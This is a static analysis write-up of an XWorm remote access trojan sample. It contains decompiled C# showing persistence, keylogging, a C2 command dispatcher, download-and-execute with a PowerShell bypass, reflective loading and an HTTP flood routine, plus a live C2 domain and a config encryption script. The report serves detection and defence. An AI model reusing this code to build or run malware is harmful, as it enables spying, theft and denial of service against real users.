# XWorm v3.0–5.0 — Static Analysis & Config Decryption

> **TLP: WHITE** — Educational & defensive research only.  
> All analysis was performed in an isolated environment. No live C2 interaction was initiated.

**Analyst:** Mohamed Aziz  
**Date:** March 2026  
**Environment:** FlareVM on VirtualBox (network-isolated during static phase)  
**Sample SHA-256:** `b4ae0aa38f19cf8c917061bcd03ee501ec97faac1582d0b8ca488f8c97c00a53`

---

## Table of Contents

1. [Sample Overview](#sample-overview)
2. [Initial Triage — Detect It Easy](#initial-triage--detect-it-easy)
3. [Decompilation — dnSpy Assembly Structure](#decompilation--dnspy-assembly-structure)
4. [Static Analysis](#static-analysis)
   - [AlgorithmAES — Key Derivation & Decryption](#algorithmAES--key-derivation--decryption)
   - [Settings Class — Encrypted Configuration](#settings-class--encrypted-configuration)
   - [Main() — Execution Flow](#main--execution-flow)
   - [Persistence Mechanisms](#persistence-mechanisms)
   - [Keylogger — XLogger](#keylogger--xlogger)
   - [C2 Reconnection Loop](#c2-reconnection-loop)
5. [Configuration Decryption](#configuration-decryption)
6. [Python Utilities](#python-utilities)
7. [IOCs](#iocs)
8. [MITRE ATT&CK Mapping](#mitre-attck-mapping)
9. [YARA Rule](#yara-rule)
10. [Messages Class — C2 Command Handler](#messages-class--c2-command-handler)
    - [Read() — Command Dispatcher](#read--command-dispatcher)
    - [RunDisk() — Drop and Execute](#rundisk--drop-and-execute)
    - [Memory() — Reflective In-Memory Plugin Execution](#memory--reflective-in-memory-plugin-execution)
    - [Monitoring() — Process Window Monitor](#monitoring--process-window-monitor)
    - [TD() — HTTP Flood DDoS](#td--http-flood-ddos)
    - [Cam() — Webcam Detection](#cam--webcam-detection)
    - [Screenshot Capture](#screenshot-capture-cap-command)
    - [Keylogger Exfiltration](#keylogger-exfiltration-offlineget-command)
11. [Helper Class — Utilities & Crypto Primitives](#helper-class--utilities--crypto-primitives)
    - [AES_Encryptor / AES_Decryptor — C2 Traffic Encryption](#aes_encryptor--aes_decryptor--c2-traffic-encryption)
    - [Compress / Decompress — GZip](#compress--decompress--gzip)
    - [ID() — Hardware Fingerprint](#id--hardware-fingerprint)
    - [PreventSleep()](#preventSleep--anti-sleep--anti-screensaver)
    - [LastAct() — Idle Time Tracker](#lastact--idle-time-tracker)
12. [ClientSocket Class — C2 Protocol Layer](#clientsocket-class--c2-protocol-layer)
    - [Protocol Wire Format](#protocol-wire-format)
    - [Registration Beacon — Info()](#registration-beacon--info)
    - [Heartbeat — Ping()](#heartbeat--ping)
14. [Dynamic Analysis](#dynamic-analysis)
15. [External References](#external-references)
13. [Uninstaller Class — Self-Removal & Update](#uninstaller-class--self-removal--update)

---

## Sample Overview

| Property | Value |
|---|---|
| Filename | `xworm.exe` |
| SHA-256 | `b4ae0aa38f19cf8c917061bcd03ee501ec97faac1582d0b8ca488f8c97c00a53` |
| Size | 35.50 KB |
| Architecture | PE32 (32-bit), GUI subsystem |
| Compiler | VB.NET → .NET Framework 4.0 (CLR v4.0.30319) |
| Packer / Loader | In-memory loading via `Assembly.Invoke` (entropy ≈ 7.47) |
| VT Detections | 54 / 66 (March 2026) |
| Family Tags | XWorm, AsyncRAT-derived, MSIL Trojan |

XWorm is a commercially sold Remote Access Trojan (RAT) that has been active since at least 2022. This sample belongs to the v3.0–5.0 family branch. It is written entirely in VB.NET and communicates over raw TCP using AES-ECB encrypted commands with a custom delimiter protocol.

---

## Initial Triage — Detect It Easy

![DIE Scan](screenshots/01_die_scan.png)

Running the sample through **Detect It Easy v3.10** immediately reveals several key attributes before any decompilation:

- **Compiler:** VB.NET (Microsoft Linker 11.0)
- **Runtime:** .NET Framework (Legacy, CLR v4.0.30319)
- **Malware signature:** `XWorm(3.0-5.0)` — matched by DIE's signature database
- **Packer indicator:** `(Heur)Packer: Compressed or packed data [Assembly invoke]`
- **Architecture:** PE32, 32-bit, Windows GUI subsystem
- **Timestamp:** `2026-02-26 04:41:05` (likely forged/build time)

The high entropy reading and the Assembly.Invoke heuristic confirm that the outer VB.NET executable acts as a **loader stub** that reflectively loads the real payload from an embedded resource entirely in memory — a common technique for bypassing file-based AV signatures.

---

## Decompilation — dnSpy Assembly Structure

![Assembly Tree](screenshots/02_assembly_tree.png)

Loading the sample into **dnSpy v6.5.1** and decompiling it reveals a clean, single-namespace structure:

```
xworm (1.0.0.0)
└── xworm.exe
    └── {} Stub
        ├── AlgorithmAES   — AES-ECB config encryption/decryption
        ├── ClientSocket   — C2 TCP connection management
        ├── Helper         — File ops, mutex, sleep helpers
        ├── Main           — Entry point & orchestration
        ├── Messages       — C2 command handler
        ├── Uninstaller    — Self-removal routine
        └── XLogger        — Keylogger (low-level keyboard hook)
```

The outer `Stub.Main()` (Token `0x06000013`) is essentially empty — a thin wrapper that invokes the real entry point. The actual logic lives in the second `Main()` overload (Token `0x06000014`).

---

## Static Analysis

### AlgorithmAES — Key Derivation & Decryption

![AlgorithmAES](screenshots/04_algorithm_aes.png)

The `AlgorithmAES` class (Token `0x0200000D`) implements a custom AES-256-ECB cipher used to encrypt every sensitive setting stored in the `Settings` class. The full decryption routine:

```csharp
public static object Decrypt(string input)
{
    RijndaelManaged rijndaelManaged = new RijndaelManaged();
    MD5CryptoServiceProvider md5CryptoServiceProvider = new MD5CryptoServiceProvider();

    byte[] array = new byte[32];
    byte[] array2 = md5CryptoServiceProvider.ComputeHash(AlgorithmAES.UTF8B(Settings.Mutex));

    Array.Copy(array2, 0, array, 0, 16);   // First 16 bytes  → positions 0–15
    Array.Copy(array2, 0, array, 15, 16);  // Same 16 bytes again → positions 15–30

    rijndaelManaged.Key  = array;
    rijndaelManaged.Mode = CipherMode.ECB;

    ICryptoTransform cryptoTransform = rijndaelManaged.CreateDecryptor();
    byte[] array3 = Convert.FromBase64String(input);
    return AlgorithmAES.UTF8BS(cryptoTransform.TransformFinalBlock(array3, 0, array3.Length));
}
```

**Key observations:**

- The 256-bit AES key is derived from an MD5 hash of the mutex string (`s5GEomZ0YdjtQjkV`), duplicated with a one-byte overlap (positions 0–15 and 15–30).
- ECB mode is used — no IV, no chaining. This is weaker than CBC/GCM but sufficient for config storage since each value is independently encrypted.
- The same `Decrypt()` method is called at runtime startup (in `Main()`) to hydrate all settings into their plaintext forms.

---

### Settings Class — Encrypted Configuration

![Settings](screenshots/05_settings_class.png)

The `Settings` class (Token `0x02000007`) holds all operator-defined configuration as static fields. Most are stored as Base64-encoded AES ciphertext; a few are plaintext.

```csharp
public class Settings
{
    public static string Host     = "+WYZT6uQ5vRq9XrQGTnfkOK8rg+eK6AFZ18W0DFqvBo=";
    public static string Port     = "IdAbp9SVeK+ongr2W9NzIA==";
    public static string KEY      = "/aBSAce0yHbdI6BhMosa3w==";
    public static string SPL      = "iHgSPpXp5qeviJMvCb/5UA==";
    public static int    Sleep    = 3;
    public static string USBNM   = "0foMo97YWg6Qfax9LP5XeQ==";
    public static string InstallDir = "%AppData%";
    public static string Mutex    = "s5GEomZ0YdjtQjkV";
    public static string LoggerPath = Interaction.Environ("temp") + "\\Log.tmp";
}
```

All ciphertext fields are decrypted at startup in `Main()` before any network or persistence activity begins.

---

### Main() — Execution Flow

![Main Start](screenshots/06_main_flow_start.png)
![Main Persistence](screenshots/07_main_flow_persistence.png)
![Main Threads](screenshots/08_main_flow_threads.png)

The real entry point (`Main()` Token `0x06000014`, `[STAThread]`) follows a structured execution sequence:

#### Phase 1 — Anti-Sandbox Delay & Config Decryption

```csharp
Thread.Sleep(checked(Settings.Sleep * 1000));   // 3-second sleep (anti-sandbox)

try {
    Settings.Host     = Conversions.ToString(AlgorithmAES.Decrypt(Settings.Host));
    Settings.Port     = Conversions.ToString(AlgorithmAES.Decrypt(Settings.Port));
    Settings.KEY      = Conversions.ToString(AlgorithmAES.Decrypt(Settings.KEY));
    Settings.SPL      = Conversions.ToString(AlgorithmAES.Decrypt(Settings.SPL));
    Settings.USBNM    = Conversions.ToString(AlgorithmAES.Decrypt(Settings.USBNM));
    Settings.InstallDir = Environment.ExpandEnvironmentVariables(Settings.InstallDir);
} catch (Exception ex) {
    Environment.Exit(0);
}
```

The initial sleep is a classic sandbox evasion technique — automated sandboxes commonly have short execution timeouts and will miss activity that follows a delay.

#### Phase 2 — Mutex Check

```csharp
if (!Helper.CreateMutex()) {
    Environment.Exit(0);
}
```

A single-instance check using the mutex value `s5GEomZ0YdjtQjkV`. If a matching mutex already exists (i.e., the malware is already running), the new instance silently exits.

#### Phase 3 — Registry Run Key Persistence

```csharp
string text = Settings.InstallDir + "\\" + Path.GetFileName(Helper.current);
MyProject.Computer.Registry.CurrentUser
    .OpenSubKey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true)
    .SetValue(Path.GetFileNameWithoutExtension(Helper.current), text);
```

Writes a value to `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` using the executable's filename (without extension) as the key name, pointing to the copy in `%AppData%`.

---

### Persistence Mechanisms

Two distinct persistence channels are established:

**1. Registry Run Key (HKCU)**

As shown above, the binary registers itself under the current user's `Run` key for execution on every login. This requires no admin privileges.

**2. Startup Folder Shortcut (.lnk)**

```csharp
string text3 = Environment.GetFolderPath(Environment.SpecialFolder.Startup)
             + "\\" + Path.GetFileNameWithoutExtension(Helper.current) + ".lnk";

object obj = Interaction.CreateObject("WScript.Shell", "");
// ... (late-binding to CreateShortcut)
NewLateBinding.LateSetComplex(obj3, null, "TargetPath",    new object[]{ text2 }, ...);
NewLateBinding.LateSetComplex(obj3, null, "WorkingDirectory", new object[]{ "" }, ...);
NewLateBinding.LateCall(obj3, null, "Save", new object[0], ...);

Helper.fileStream = new FileStream(text3, FileMode.Open);
```

A `.lnk` shortcut is created in the user's Startup folder via `WScript.Shell.CreateShortcut()` (invoked through COM late-binding to avoid direct API imports). The file stream is immediately opened, which also locks the shortcut file against deletion.

**3. AppData Binary Drop**

Before the shortcut is created, the binary copies itself to `%AppData%\<original_filename>`:

```csharp
string text2 = Settings.InstallDir + "\\" + Path.GetFileName(Helper.current);
if (File.Exists(text2)) {
    FileInfo fileInfo2 = new FileInfo(text2);
    fileInfo2.Delete();
}
Thread.Sleep(1000);
File.WriteAllBytes(text2, File.ReadAllBytes(Helper.current));
```

---

### Keylogger — XLogger

The `XLogger` class implements a **low-level keyboard hook** using `SetWindowsHookEx` with `WH_KEYBOARD_LL` (hook ID 13). Key events are captured via `CallNextHookEx` and logged to the path defined in `Settings.LoggerPath` (`%TEMP%\Log.tmp`).

Relevant exported methods visible in the assembly tree:

- `callk()` — installs the hook and starts logging
- `GetActiveWindowTitle()` — captures the foreground window title per keystroke (for context)
- `GetForegroundWindow()`, `GetKeyboardLayout()`, `GetKeyboardState()`, `GetKeyState()`, `MapVirtualKey()` — Win32 imports for full keyboard state resolution

The keylogger runs in its own dedicated thread spawned early in `Main()`:

```csharp
new Thread(delegate {
    XLogger.callk();
}).Start();
```

---

### C2 Reconnection Loop

The second thread runs the C2 communication loop, which persistently tries to re-establish the connection if dropped:

```csharp
Thread thread2 = new Thread(delegate {
    for (;;) {
        Thread.Sleep(new Random().Next(3000, 10000));  // Jitter: 3–10 sec
        if (!ClientSocket.isConnected) {
            ClientSocket.isDisconnected();
            ClientSocket.BeginConnect();
        }
        ClientSocket.allDone.WaitOne();
    }
});
```

The randomized sleep interval (3–10 seconds) provides jitter to make traffic patterns less regular and harder to detect via anomaly-based network monitoring.

---

## Configuration Decryption

All sensitive settings are AES-256-ECB encrypted using a key derived from the plaintext mutex value. Below is the full decrypted configuration extracted from this sample:

| Setting | Encrypted (Base64) | Decrypted Value | Purpose |
|---|---|---|---|
| `Host` | `+WYZT6uQ5vRq9XrQGTnfkOK8rg+eK6AFZ18W0DFqvBo=` | `jerrymac2008.duckdns.org` | Primary C2 domain (DuckDNS DDNS) |
| `Port` | `IdAbp9SVeK+ongr2W9NzIA==` | `4078` | TCP port |
| `KEY` | `/aBSAce0yHbdI6BhMosa3w==` | `<123456789>` | AES key for C2 command encryption |
| `SPL` | `iHgSPpXp5qeviJMvCb/5UA==` | `<Xwormmm>` | Command/message delimiter |
| `USBNM` | `0foMo97YWg6Qfax9LP5XeQ==` | `USB.exe` | USB spreading module filename |
| `Sleep` | *(plaintext)* | `3` | Anti-sandbox delay (seconds) |
| `InstallDir` | *(plaintext)* | `%AppData%` | Persistence drop location |
| `Mutex` | *(plaintext)* | `s5GEomZ0YdjtQjkV` | Single-instance check + AES key source |
| `LoggerPath` | *(plaintext)* | `%temp%\Log.tmp` | Keylogger output file |

**Live C2 at time of analysis:** `jerrymac2008.duckdns.org:4078`  
**C2 protocol:** Raw TCP · AES-ECB · key `<123456789>` · delimiter `<Xwormmm>`

---

## Python Utilities

These scripts exactly replicate XWorm's `AlgorithmAES` logic, including the non-standard key construction (MD5 hash duplicated with a one-byte overlap into a 32-byte buffer).

### `xworm_crypto.py`

```python
import hashlib
import base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad


def make_xworm_key(mutex: str = "s5GEomZ0YdjtQjkV") -> bytes:
    """
    Replicates XWorm's key derivation:
      1. MD5-hash the mutex string (UTF-8)
      2. Copy the 16-byte digest into a 32-byte buffer twice,
         with the second copy starting at index 15 (one-byte overlap).
    """
    md5 = hashlib.md5(mutex.encode("utf-8")).digest()
    key = bytearray(32)
    key[0:16]  = md5   # positions 0–15
    key[15:31] = md5   # positions 15–30 (overlap at byte 15)
    return bytes(key)


def xworm_encrypt(plaintext: str, mutex: str = "s5GEomZ0YdjtQjkV") -> str:
    """Encrypt a string using XWorm's AES-256-ECB scheme."""
    key    = make_xworm_key(mutex)
    padded = pad(plaintext.encode("utf-8"), AES.block_size)
    cipher = AES.new(key, AES.MODE_ECB)
    return base64.b64encode(cipher.encrypt(padded)).decode("ascii")


def xworm_decrypt(b64_str: str, mutex: str = "s5GEomZ0YdjtQjkV") -> str:
    """Decrypt a Base64-encoded XWorm config value."""
    key  = make_xworm_key(mutex)
    data = base64.b64decode(b64_str)
    cipher = AES.new(key, AES.MODE_ECB)
    decrypted = cipher.decrypt(data)
    try:
        return unpad(decrypted, AES.block_size).decode("utf-8")
    except ValueError:
        return decrypted.rstrip(b"\x00").decode("utf-8", errors="ignore")


if __name__ == "__main__":
    MUTEX = "s5GEomZ0YdjtQjkV"

    encrypted_fields = {
        "Host":  "+WYZT6uQ5vRq9XrQGTnfkOK8rg+eK6AFZ18W0DFqvBo=",
        "Port":  "IdAbp9SVeK+ongr2W9NzIA==",
        "KEY":   "/aBSAce0yHbdI6BhMosa3w==",
        "SPL":   "iHgSPpXp5qeviJMvCb/5UA==",
        "USBNM": "0foMo97YWg6Qfax9LP5XeQ==",
    }

    print("=== XWorm Config Decryption ===")
    for field, ciphertext in encrypted_fields.items():
        print(f"  {field:8s}: {xworm_decrypt(ciphertext, MUTEX)}")

    print("\n=== Encrypt a new value ===")
    print(f"  test.c2.com → {xworm_encrypt('test.c2.com', MUTEX)}")
```

**Requirements:** `pip install pycryptodome`

**Expected output:**
```
=== XWorm Config Decryption ===
  Host    : jerrymac2008.duckdns.org
  Port    : 4078
  KEY     : <123456789>
  SPL     : <Xwormmm>
  USBNM   : USB.exe
```

---

## IOCs

### Network

| Type | Value | Note |
|---|---|---|
| Domain | `jerrymac2008.duckdns.org` | C2 (DuckDNS DDNS) |
| Port | `4078` | TCP |
| Protocol | Raw TCP + AES-ECB | delimiter `<Xwormmm>` |

### File System

| Path | Description |
|---|---|
| `%AppData%\<malware_name>.exe` | Persistence copy |
| `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\<n>.lnk` | Startup shortcut |
| `%TEMP%\Log.tmp` | Keylogger output |

### Registry

| Key | Value Name | Data |
|---|---|---|
| `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` | `<exe_name_no_ext>` | `%AppData%\<malware>.exe` |

### Hash

| Type | Value |
|---|---|
| SHA-256 | `b4ae0aa38f19cf8c917061bcd03ee501ec97faac1582d0b8ca488f8c97c00a53` |

### Mutex

| Value |
|---|
| `s5GEomZ0YdjtQjkV` |

---

## MITRE ATT&CK Mapping

| Tactic | Technique | ID | Implementation |
|---|---|---|---|
| Execution | User Execution | T1204 | Delivered as executable, user-launched |
| Defense Evasion | Virtualization/Sandbox Evasion | T1497.003 | `Thread.Sleep(3000)` before execution |
| Defense Evasion | Obfuscated Files or Information | T1027 | AES-ECB encrypted config, Assembly.Invoke loader |
| Defense Evasion | Reflective Code Loading | T1620 | In-memory payload via `Assembly.Invoke` |
| Persistence | Registry Run Keys | T1547.001 | `HKCU\...\Run` key |
| Persistence | Shortcut Modification | T1547.009 | `.lnk` in Startup folder via WScript.Shell |
| Credential Access | Input Capture: Keylogging | T1056.001 | `SetWindowsHookEx (WH_KEYBOARD_LL)` → `%TEMP%\Log.tmp` |
| Collection | Data from Local System | T1005 | Keylogger log, active window title capture |
| Command & Control | Application Layer Protocol | T1071 | Raw TCP with custom AES-ECB framing |
| Command & Control | Encrypted Channel | T1573.001 | AES-ECB, key `<123456789>`, splitter `<Xwormmm>` |
| Command & Control | Dynamic Resolution | T1568.002 | DuckDNS DDNS (`jerrymac2008.duckdns.org`) |
| Lateral Movement | Replication Through Removable Media | T1091 | USB spreading module (`USB.exe`) |
| Impact | Data Exfiltration | T1041 | Keylogger data exfil over established C2 channel |
| Execution | Command and Scripting Interpreter: PowerShell | T1059.001 | `RunDisk` executes `.ps1` payloads via `-ExecutionPolicy Bypass` |
| Execution | Shared Modules | T1129 | `Memory()` loads .NET assembly via `AppDomain.CurrentDomain.Load()` |
| Collection | Screen Capture | T1113 | `$Cap` command captures primary screen, resizes to 256×156 JPEG, exfiltrates |
| Collection | Video Capture | T1125 | `Cam()` enumerates webcam drivers via `avicap32.dll` |
| Discovery | Process Discovery | T1057 | `Monitoring()` enumerates all running processes every second |
| Impact | Network Denial of Service | T1498 | `TD()` HTTP flood — 20 threads, randomised User-Agent, configurable duration |
| Impact | System Shutdown/Reboot | T1529 | `PCShutdown`, `PCRestart`, `PCLogoff` via `shutdown.exe` |
| Defense Evasion | Impair Defenses: Disable or Modify Tools | T1562 | `PreventSleep()` calls `SetThreadExecutionState(ES_CONTINUOUS|ES_DISPLAY_REQUIRED|ES_SYSTEM_REQUIRED)` |
| Discovery | System Information Discovery | T1082 | `ID()` hashes CPU count, username, hostname, OS version, drive size for victim fingerprint |
| Discovery | Query Registry | T1012 | `Antivirus()` queries WMI `root\\SecurityCenter2\\AntivirusProduct` |
| Command & Control | Ingress Tool Transfer | T1105 | `LN` command downloads file from operator-supplied URL via `WebClient.DownloadFile` |

---

## YARA Rule

```yara
rule XWorm_v3_v5_VBNet
{
    meta:
        description = "Detects XWorm v3.0–5.0 VB.NET samples based on encrypted config structure and mutex pattern"
        author      = "Mohamed Aziz"
        date        = "2026-03-01"
        reference   = "https://github.com/YOUR_USERNAME/xworm-analysis"
        tlp         = "WHITE"
        hash        = "b4ae0aa38f19cf8c917061bcd03ee501ec97faac1582d0b8ca488f8c97c00a53"

    strings:
        $enc_host  = "+WYZT6uQ5vRq9XrQGTnfkOK8rg+eK6AFZ18W0DFqvBo=" wide ascii
        $enc_spl   = "iHgSPpXp5qeviJMvCb/5UA==" wide ascii
        $mutex     = "s5GEomZ0YdjtQjkV" wide ascii
        $class1    = "AlgorithmAES" wide ascii
        $class2    = "XLogger" wide ascii
        $class3    = "ClientSocket" wide ascii
        $class4    = "Uninstaller" wide ascii
        $log_path  = "Log.tmp" wide ascii
        $usb_mod   = "USB.exe" wide ascii

    condition:
        uint16(0) == 0x5A4D and
        (
            ($enc_host and $enc_spl) or
            ($mutex and 2 of ($class1, $class2, $class3, $class4)) or
            (3 of ($class1, $class2, $class3, $class4, $log_path, $usb_mod))
        )
}
```

---

## Messages Class — C2 Command Handler

The `Messages` class (Token `0x0200000A`) is the core of the RAT. It contains the full C2 command dispatcher (`Read()`), all capability implementations, and the P/Invoke imports for screen and webcam capture. Every inbound C2 message is routed through `Read()`.

---

### Read() — Command Dispatcher

`Read(byte[] b)` (Token `0x0600002A`) is the central command handler. It decrypts every incoming C2 packet, splits on the `SPL` delimiter, and dispatches on the first token:

```csharp
public static void Read(byte[] b)
{
    string[] array = Strings.Split(Helper.AES_Decryptor(b), Conversions.ToString(Messages.SPL), -1, CompareMethod.Binary);
    string text = array[0];   // command token

    if (Operators.CompareString(text, "rec",       false) == 0) { Helper.CloseMutex(); Application.Restart(); Environment.Exit(0); }
    else if (Operators.CompareString(text, "CLOSE", false) == 0) { ClientSocket.S.Shutdown(SocketShutdown.Both); ClientSocket.S.Close(); Environment.Exit(0); }
    else if (Operators.CompareString(text, "uninstall", false) == 0) { Uninstaller.UNS(false, null, null); }
    else if (Operators.CompareString(text, "update",    false) == 0) { Uninstaller.UNS(true, array[1], Helper.Decompress(Helper.SB(array[2]))); }
    else if (Operators.CompareString(text, "DW",        false) == 0) { Messages.RunDisk(array[1], Helper.Decompress(Helper.SB(array[2]))); }
    else if (Operators.CompareString(text, "FM",        false) == 0) { Messages.Memory(Helper.Decompress(Helper.SB(array[1]))); }
    else if (Operators.CompareString(text, "LN",        false) == 0) { /* download URL → temp path → Process.Start */ }
    else if (Operators.CompareString(text, "Urlopen",   false) == 0) { Messages.OpenUrl(array[1], false); }
    else if (Operators.CompareString(text, "Urlhide",   false) == 0) { Messages.OpenUrl(array[1], true); }
    else if (Operators.CompareString(text, "PCShutdown",false) == 0) { Interaction.Shell("shutdown.exe /f /s /t 0", AppWinStyle.Hide, false, -1); }
    else if (Operators.CompareString(text, "PCRestart", false) == 0) { Interaction.Shell("shutdown.exe /f /r /t 0", AppWinStyle.Hide, false, -1); }
    else if (Operators.CompareString(text, "PCLogoff",  false) == 0) { Interaction.Shell("shutdown.exe -L",         AppWinStyle.Hide, false, -1); }
    else if (Operators.CompareString(text, "StartDDos", false) == 0) { /* spawn DDos thread → Messages.TD(array[1]) */ }
    else if (Operators.CompareString(text, "StopDDos",  false) == 0) { Messages.DDos.Abort(); }
    else if (Operators.CompareString(text, "StartReport",false) == 0) { /* spawn ReportWindow thread → Messages.Monitoring(array[1]) */ }
    else if (Operators.CompareString(text, "StopReport",false) == 0) { Messages.ReportWindow.Abort(); }
    else if (Operators.CompareString(text, "Xchat",     false) == 0) { ClientSocket.Send("Xchat" + SPL + Helper.ID()); }
    else if (Operators.CompareString(text, "DDos",      false) == 0) { ClientSocket.Send("DDos"); }
    else if (Operators.CompareString(text, "ngrok",     false) == 0) { ClientSocket.Send("ngrok" + SPL + Helper.ID()); }
    else if (Operators.CompareString(text, "plugin",    false) == 0) { /* plugin load or request */ }
    else if (Operators.CompareString(text, "OfflineGet",false) == 0) { /* exfiltrate keylog */ }
    else if (Operators.CompareString(text, "$Cap",      false) == 0) { /* screenshot capture */ }
    else if (Operators.CompareString(text, "MessageBox",false) == 0) { MessageBox.Show(array[1]); }
    // ... catch (Exception ex7) → Messages.SendError(ex7.Message)
}
```

**Full command table:**

| Command | Arguments | Action |
|---|---|---|
| `rec` | — | Close mutex, restart process, reconnect to C2 |
| `CLOSE` | — | Shutdown socket, kill process |
| `uninstall` | — | Self-removal via `Uninstaller.UNS(false)` |
| `update` | `[1]` new filename, `[2]` compressed binary | Replace binary with new payload, re-execute |
| `DW` | `[1]` extension, `[2]` compressed binary | Write to temp path, execute (PowerShell bypass if `.ps1`) |
| `FM` | `[1]` compressed binary | Reflective in-memory load via `Memory()` |
| `LN` | `[1]` save name, `[2]` URL | Download file from URL → temp path → `Process.Start` |
| `Urlopen` | `[1]` URL | Open URL visibly in browser |
| `Urlhide` | `[1]` URL | Open URL hidden (no window) |
| `PCShutdown` | — | `shutdown.exe /f /s /t 0` |
| `PCRestart` | — | `shutdown.exe /f /r /t 0` |
| `PCLogoff` | — | `shutdown.exe -L` |
| `StartDDos` | `[1]` target spec | Start HTTP flood DDoS thread via `TD()` |
| `StopDDos` | — | Abort DDoS thread |
| `StartReport` | `[1]` comma-separated process name list | Start process-monitoring thread via `Monitoring()` |
| `StopReport` | — | Abort monitoring thread |
| `Xchat` | — | Send back `Xchat` + victim ID (reverse chat/shell handshake) |
| `DDos` | — | Send back `DDos` status confirmation |
| `ngrok` | — | Send back `ngrok` + victim ID (tunnel info) |
| `plugin` | `[1]` compressed binary or null | Load plugin in-memory or request plugin bytes from C2 |
| `OfflineGet` | — | Exfiltrate full keylogger log (`%TEMP%\Log.tmp`) to C2 |
| `$Cap` | — | Capture screenshot, compress, send to C2 |
| `MessageBox` | `[1]` message text | Display `MessageBox.Show()` on victim screen |

---

### RunDisk() — Drop and Execute

`RunDisk(string Extension, byte[] Data)` (Token `0x06000034`) writes a received payload to disk and executes it:

```csharp
private static void RunDisk(string Extension, byte[] Data)
{
    object obj = Path.Combine(Path.GetTempPath(), Helper.GetRandomString(6) + Extension);
    File.WriteAllBytes(Conversions.ToString(obj), Data);
    Thread.Sleep(500);

    if (Extension.ToLower().EndsWith(".ps1"))
    {
        Process process = Process.Start(new ProcessStartInfo("powershell.exe")
        {
            WindowStyle = ProcessWindowStyle.Hidden,
            Arguments   = Conversions.ToString(Operators.AddObject(
                              Operators.AddObject("-ExecutionPolicy Bypass -File \"", obj), "\""))
        });
    }
    else
    {
        // late-binding Process.Start via NewLateBinding.LateCall
    }
}
```

- Payload is written to `%TEMP%\<6-char random>.<extension>`
- `.ps1` payloads are launched via `powershell.exe -ExecutionPolicy Bypass` with hidden window
- All other extensions are launched via COM late-binding `Process.Start`

---

### Memory() — Reflective In-Memory Plugin Execution

`Memory(byte[] buffer)` (Token `0x06000035`) loads and executes a .NET assembly entirely in memory without touching disk:

```csharp
private static object Memory(byte[] buffer)
{
    try
    {
        Assembly assembly   = AppDomain.CurrentDomain.Load(buffer);
        MethodInfo entryPoint = assembly.EntryPoint;
        object objectValue  = RuntimeHelpers.GetObjectValue(assembly.CreateInstance(entryPoint.Name));
        object[] array      = new object[1];

        if (entryPoint.GetParameters().Length == 0)
            array = null;

        entryPoint.Invoke(RuntimeHelpers.GetObjectValue(objectValue), array);
    }
    catch (Exception ex) { }

    object obj;
    return obj;
}
```

Used by both the `FM` command (direct binary push) and the `plugin` command. The operator can push any .NET assembly and have it execute in the context of the malware process with no file drop.

---

### Monitoring() — Process Window Monitor

`Monitoring(string Data)` (Token `0x0600002F`) watches running processes for specific window titles and reports back to the C2 when a target application is opened:

```csharp
public static void Monitoring(string Data)
{
    List<string> list = new List<string>();
    foreach (string obj in Strings.Split(Data, ",", -1, CompareMethod.Binary))
        list.Add(Conversions.ToString(NewLateBinding.LateGet(obj, null, "ToLower", new object[0], null, null, null)));

    int num = 30;
    checked
    {
        while (ClientSocket.isConnected)
        {
            foreach (Process process in Process.GetProcesses())
            {
                if (!string.IsNullOrEmpty(process.MainWindowTitle))
                {
                    if (list.Any(new Func<string, bool>(process.MainWindowTitle.ToLower().Contains)))
                    {
                        num = 0;
                        Messages.SendMSG("Open [" + process.MainWindowTitle.ToLower() + "]");
                    }
                }
            }
            num++;
            Thread.Sleep(1000);
        }
    }
}
```

The operator sends a comma-separated list of target process name substrings (e.g. `chrome,firefox,wallet`). Every second, the malware scans all running process window titles — if any contain a target string, it sends an alert back to C2. This is used for surveillance and banking/crypto wallet targeting.

---

### TD() — HTTP Flood DDoS

`TD(string Input)` (Token `0x0600002E`) implements an HTTP flood attack:

```csharp
public static void TD(string Input)
{
    string Host = Input.Split(':')[0];
    string Port = Input.Split(':')[1];
    int    num  = Convert.ToInt32(Input.Split(':')[2]) * 60;   // duration in seconds

    TimeSpan timeSpan = TimeSpan.FromSeconds((double)num);
    Stopwatch stopwatch = new Stopwatch();
    stopwatch.Start();

    while (timeSpan > stopwatch.Elapsed && ClientSocket.isConnected)
    {
        int num2 = 0;
        do
        {
            Thread thread = new Thread(delegate {
                try
                {
                    Socket socket = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
                    socket.Connect(Host, Convert.ToInt32(Port));
                    string text = string.Concat(new string[] {
                        "POST / HTTP/1.1\r\nHost: ", Host,
                        "\r\nConnection: keep-alive\r\nContent-Type: application/x-www-form-urlencoded\r\nUser-Agent: ",
                        Helper.userAgents[new Random().Next(Helper.userAgents.Length)],
                        "\r\nContent-Length: 5235\r\n\r\n"
                    });
                    byte[] bytes = Encoding.UTF8.GetBytes(text);
                    socket.Send(bytes, 0, bytes.Length, SocketFlags.None);
                    Thread.Sleep(2500);
                    socket.Dispose();
                }
                catch (Exception ex) { }
            });
            thread.Start();
            num2++;
        }
        while (num2 < 19);   // 20 threads per round

        Thread.Sleep(5000);
    }
}
```

- Input format: `host:port:duration_minutes`
- Spawns 20 concurrent threads per round, each sending an HTTP POST with a random User-Agent and a 5235-byte Content-Length body
- Continues until the configured duration expires or the C2 connection drops
- Controlled by `StartDDos` / `StopDDos` commands

---

### Cam() — Webcam Detection

`Cam()` (Token `0x06000033`) checks whether the victim has a webcam by enumerating video capture drivers via `avicap32.dll`:

```csharp
public static bool Cam()
{
    checked
    {
        try
        {
            int num = 0;
            for (;;)
            {
                string text  = null;
                short  num2  = (short)num;
                string text2 = Strings.Space(100);
                if (Messages.capGetDriverDescriptionA(num2, ref text2, 100, ref text, 100))
                    break;
                num++;
                if (num > 4)
                    goto Block_3;
            }
            return true;
            Block_3:;
        }
        catch (Exception ex) { }
        return false;
    }
}
```

Iterates driver indices 0–4 via `capGetDriverDescriptionA`. Returns `true` if a capture driver responds — used by the C2 panel to show a webcam icon on the victim entry.

**P/Invoke imports from `avicap32.dll`:**

```csharp
[DllImport("avicap32.dll")]
public static extern IntPtr capCreateCaptureWindowA(
    string lpszWindowName, int dwStyle, int X, int Y,
    int nWidth, int nHeight, int hwndParent, int nID);

[DllImport("avicap32.dll", CharSet = CharSet.Ansi, ExactSpelling = true, SetLastError = true)]
